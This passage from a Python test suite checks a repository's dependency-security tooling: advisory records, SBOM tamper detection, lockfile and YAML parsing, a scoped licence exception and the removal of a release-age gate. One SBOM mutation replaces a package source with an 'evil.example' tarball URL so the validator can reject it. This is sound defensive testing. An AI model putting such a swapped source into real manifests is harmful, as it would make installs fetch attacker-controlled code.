        not_a_list = copy.deepcopy(good)
        not_a_list["contained_advisories"] = {"glob-lib": True}
        self.assertTrue(ds.policy_errors(not_a_list))
        # The license/supply-chain exception mechanism still cannot touch an advisory.
        hidden = copy.deepcopy(good)
        hidden["exceptions"].append({**hidden["exceptions"][0], "id": "hide-advisory", "resolves": ["vulnerability"]})
        self.assertTrue(any("mandatory control" in e for e in ds.policy_errors(hidden)))

    def test_repository_records_are_exact_and_assessed(self):
        policy = json.loads((ROOT / ds.POLICY_PATH).read_text())
        graph = ds.Graph((ROOT / "pnpm-lock.yaml").read_bytes())
        for entry in policy.get("contained_advisories") or []:
            with self.subTest(entry["advisory"]):
                self.assertTrue((ROOT / entry["record"]).is_file())
                if entry["identity"] in graph.packages:  # a record left behind after an upgrade is inert, never a failure
                    self.assertEqual(entry["integrity"], graph.integrity(entry["identity"]))
                    self.assertNotIn(entry["identity"], ds.production_paths(graph))


class SbomGate(Harness):
    def setUp(self):
        super().setUp()
        self.run_gate()

    def test_m_complete_computed_inventory_passes(self):
        status, errors = self.validate_sbom()
        self.assertEqual(status, 0, errors)

    def test_m_missing_duplicate_unknown_tampered_and_orphaned_components_fail(self):
        def edit(mutate):
            document = self.sbom()
            mutate(document)
            return document
        mutations = {
            "missing": lambda d: d["components"].pop(),
            "duplicate": lambda d: d["components"].append(copy.deepcopy(d["components"][0])),
            "unknown": lambda d: d["components"][0].update(version="0.0.0-unreviewed"),
            "integrity": lambda d: d["components"][0]["externalReferences"][0]["hashes"][0].update(content="00" * 64),
            "source": lambda d: d["components"][0]["externalReferences"][0].update(url="https://evil.example/x.tgz"),
            "fabricated edge": lambda d: d["dependencies"][1]["dependsOn"].append(d["dependencies"][2]["ref"]),
            "dangling edge": lambda d: d["dependencies"][1]["dependsOn"].append("pkg:npm/nowhere@1.0.0"),
            "root edges": lambda d: [entry["dependsOn"].clear() for entry in d["dependencies"]],
            "root license": lambda d: d["metadata"]["component"].update(licenses=[{"license": {"id": "MIT"}}]),
            "format": lambda d: d.update(specVersion="1.5"),
        }
        for label, mutate in mutations.items():
            with self.subTest(corruption=label):
                status, errors = self.validate_sbom(edit(mutate))
                self.assertNotEqual(status, 0, label)

    def test_m_unreachable_component_fails_for_the_right_reason(self):
        document = self.sbom()
        tool_kit = next(e for e in document["dependencies"] if e["ref"] == sbom_verify.purl("tool-kit@2.0.0"))
        tool_kit["dependsOn"] = [ref for ref in tool_kit["dependsOn"] if ref != sbom_verify.purl("tiny-helper@1.1.0")]
        status, errors = self.validate_sbom(document)
        self.assertNotEqual(status, 0)
        self.assertIn("unreachable from the root", errors)

    def test_l_sbom_refuses_missing_foreign_or_non_pass_evidence(self):
        evidence_path = self.temp / ds.EVIDENCE_NAME
        good = evidence_path.read_text()
        for label, mutate in (("missing", lambda e: None), ("other revision", lambda e: e.update(revision=OTHER_REVISION)),
                              ("review decision", lambda e: e.update(decision=ds.REVIEW)),
                              ("other lockfile", lambda e: e["lockfile"].update(sha256="0" * 64)),
                              ("other policy", lambda e: e["policy"].update(sha256="0" * 64)),
                              ("package dropped", lambda e: e["packages"].pop())):
            with self.subTest(evidence=label):
                evidence = json.loads(good)
                if label == "missing":
                    evidence_path.unlink()
                else:
                    mutate(evidence)
                    evidence_path.write_text(json.dumps(evidence))
                status, errors = self.validate_sbom()
                self.assertNotEqual(status, 0, label)
                evidence_path.write_text(good)


class GraphParsing(unittest.TestCase):
    def test_section_13_is_confined_to_reviewed_archives_under_cloak(self):
        graph = ds.Graph((ROOT / "pnpm-lock.yaml").read_text())
        workspace = ds.parse_yaml((ROOT / "pnpm-workspace.yaml").read_text())
        manifests = ds.workspace_manifests(ROOT, workspace)
        licenses = ds.load_policy(ROOT)[0]["licenses"]
        scope = licenses["cloak_section_13"]
        def accepted():
            return ds.cloak_section_13(ROOT, scope, graph, manifests, workspace, ds.dependent_edges(graph))
        self.assertEqual(accepted(), ds._CLOAK_GPL)
        self.assertEqual(len(accepted()), 11)
        self.assertEqual(ds.evaluate_license("GPL-3.0", licenses)[0], "prohibited")
        release = "snarkjs@0.7.6"
        with patch.dict(graph.packages[release]["resolution"], integrity=integrity_of("changed")):
            self.assertNotIn(release, accepted())
        with patch.dict(manifests["apps/reference-dapp"], license="Apache-2.0"):
            self.assertFalse(accepted())
        with patch.dict(graph.patched, {"circomlibjs@0.1.7": "0" * 64}):
            self.assertFalse(accepted())
        with patch.dict(graph.patched, {"snarkjs@0.7.6": "0" * 64}):
            self.assertFalse(accepted())
        with patch.dict(graph.children, {"circomlibjs@0.1.7": {"ethers@5.8.0"}}):
            self.assertFalse(accepted())
        for name, reference in [("@cloak.dev/sdk", "0.2.26"), ("snarkjs", "0.7.6"),
                                ("alias", "snarkjs@0.7.6"), ("app", "link:../../apps/reference-dapp")]:
            with self.subTest(name=name), patch.dict(graph.direct, {"packages/developer-sdk": {
                    name: {"group": "devDependencies", "version": reference}}}):
                self.assertNotIn("wasmcurves@0.2.2", accepted())
        for change in ({"importer": "packages/action-registry"}, {"sdk": "@cloak.dev/sdk@latest"},
                       {"circomlibjs_patch_sha256": "0" * 64}, {"sdk_integrity": integrity_of("other-sdk")},
                       {"archives": {**scope["archives"], "other@0.1.0": integrity_of("other")}}):
            with patch.dict(scope, change):
                self.assertTrue(ds.license_scope_errors(licenses))

    def test_yaml_subset_matches_pnpm_shapes(self):
        text = ("# comment\npackages:\n  - packages/*\n  - 'apps/x'\nminimumReleaseAge: 0\noverrides:\n  '@a/b@1.0.0>c': 1.2.3  # trailing\n"
                "  d: '-'\nnested:\n  key: {integrity: sha512-abc==, tarball: 'https://x/y#z'}\n  list: [linux, darwin]\n  empty: {}\n"
                "  flag: true\n  quoted: 'it''s'\n")
        self.assertEqual(ds.parse_yaml(text), {
            "packages": ["packages/*", "apps/x"], "minimumReleaseAge": 0, "overrides": {"@a/b@1.0.0>c": "1.2.3", "d": "-"},
            "nested": {"key": {"integrity": "sha512-abc==", "tarball": "https://x/y#z"}, "list": ["linux", "darwin"], "empty": {},
                       "flag": True, "quoted": "it's"}})
        self.assertEqual(ds.parse_yaml("deprecated: |-\n  line one\n  # kept\n\n  line three\nnext: >\n  folded\n  text\n"),
                         {"deprecated": "line one\n# kept\n\nline three", "next": "folded text\n"})
        for invalid in ("a:\n\tb: 1\n", "a: 1\na: 2\n", "a: {b: 1\n", "!!str dangerouslyAllowAllBuilds: true\n", "a: &x 1\nb: *x\n",
                        "<<: {a: 1}\n", "\ufeffa: 1\n", "---\na: 1\n", "%YAML 1.2\na: 1\n", "a: !!bool true\n", "a: [!!str x]\n", "{a: 1}\n"):
            with self.subTest(invalid=invalid), self.assertRaises(ValueError):
                ds.parse_yaml(invalid)

    def test_repository_lockfile_is_fully_derived(self):
        graph = ds.Graph((ROOT / "pnpm-lock.yaml").read_text())
        # Several peer-resolved snapshots may share one package; every snapshot must name a locked package and vice versa.
        self.assertEqual({ds.base_identity(key) for key in graph.snapshots}, set(graph.identities()))
        self.assertTrue(all(graph.integrity(identity).startswith("sha512-") for identity in graph.identities()))
        self.assertEqual(set(graph.importers), set(ds.workspace_manifests(ROOT, ds.parse_yaml((ROOT / "pnpm-workspace.yaml").read_text()))))
        self.assertEqual(ds.policy_errors(json.loads((ROOT / ds.POLICY_PATH).read_text())), [])

    def test_identity_helpers(self):
        self.assertEqual(ds.base_identity("next@16.4.1(react@19.3.0)(react-dom@19.3.0)"), "next@16.4.1")
        self.assertEqual(ds.dependency_identity("zod", "4.6.6"), "zod@4.6.6")
        self.assertEqual(ds.dependency_identity("alias", "real-pkg@1.0.0"), "real-pkg@1.0.0")
        self.assertIsNone(ds.dependency_identity("@x/y", "link:../y"))


class NoReleaseAgeGate(unittest.TestCase):
    """Test R: no release-age gate, waiver requirement or hidden pnpm default remains."""

    def files(self):
        paths = [".npmrc", "pnpm-workspace.yaml", ds.POLICY_PATH, governance_lite.SBOM_SCRIPT]
        return {path: (ROOT / path).read_text() for path in paths}

    def test_repository_has_no_release_age_gate(self):
        files = self.files()
        self.assertEqual(governance_lite.release_age_errors(files), [])
        self.assertEqual(ds.parse_yaml(files["pnpm-workspace.yaml"])["minimumReleaseAge"], 0)
        self.assertEqual(json.loads(files[ds.POLICY_PATH])["release_age"]["minimum_minutes"], 0)
        self.assertFalse((ROOT / "docs/security/COLOSSEUM-DEPENDENCY-AGE-WAIVER.json").exists())
        for script in ("scripts/dependency_security.py", "scripts/bootstrap-ci.py", "scripts/governance_lite.py", "scripts/sbom_verify.py"):
            body = (ROOT / script).read_text()
            self.assertNotRegex(body, r"timedelta\(\s*(?:minutes=10080|days=7)", script)
            self.assertNotIn("minimumReleaseAgeExclude:", body.replace('"minimumReleaseAgeExclude"', ""), script)

    def test_reintroduced_or_hidden_release_age_fails(self):
        workspace = self.files()["pnpm-workspace.yaml"]
        for label, body in (("seven days", workspace.replace("minimumReleaseAge: 0", "minimumReleaseAge: 10080")),
                            ("one day", workspace.replace("minimumReleaseAge: 0", "minimumReleaseAge: 1440")),
                            ("hidden pnpm default", workspace.replace("minimumReleaseAge: 0\n", "")),
                            ("waiver list", workspace + "minimumReleaseAgeExclude:\n  - left-pad@1.3.0\n"),
                            ("strict mode", workspace + "minimumReleaseAgeStrict: true\n")):
            with self.subTest(change=label):
                self.assertTrue(governance_lite.release_age_errors({**self.files(), "pnpm-workspace.yaml": body}))
        self.assertTrue(governance_lite.release_age_errors({**self.files(), ".npmrc": self.files()[".npmrc"] + "minimum-release-age=10080\n"}))


if __name__ == "__main__":
    unittest.main()
